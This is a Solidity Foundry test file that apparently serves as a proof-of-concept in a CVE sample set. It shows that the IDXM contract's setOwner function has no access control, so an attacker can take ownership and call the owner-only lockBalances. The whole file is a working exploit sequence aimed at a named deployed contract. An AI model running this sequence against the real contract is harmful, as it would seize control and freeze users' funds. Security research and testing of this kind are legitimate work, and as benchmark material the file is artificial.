// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0xcc13fc627effd6e35d2d2706ea3c4d7396c610ea
// Bug: setOwner(address) has no access-control modifier, so any caller can set owner.
// Test: attacker calls setOwner(attacker), becomes owner() and can then call onlyOwner lockBalances().
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

contract IDXM_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address t;

    function _call(address who, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who);
        (ok, ret) = t.call(data);
    }
    function _u(bytes memory data) internal view returns (uint256) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (uint256));
    }
    function _a(bytes memory data) internal view returns (address) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (address));
    }

    function setUp() public {
        vm.deal(deployer, 100 ether); vm.deal(victim, 100 ether); vm.deal(attacker, 1 ether);
        vm.prank(deployer);
        t = deployCode("IDXM.sol:IDXM");

    }

    function test_setOwner_attackerTakesOwnership() public {
        assertTrue(_a(abi.encodeWithSignature("owner()")) != attacker);
        (bool okBefore,) = _call(attacker, abi.encodeWithSignature("lockBalances()"));
        assertFalse(okBefore, "privileged call blocked before");
        (bool ok,) = _call(attacker, abi.encodeWithSignature("setOwner(address)", address(0xBAD)));
        assertTrue(ok, "unprivileged call to setOwner succeeds");
        assertEq(_a(abi.encodeWithSignature("owner()")), attacker, "attacker is now owner");
        (bool okAfter,) = _call(attacker, abi.encodeWithSignature("lockBalances()"));
        assertTrue(okAfter, "privileged call allowed after");
    }
}
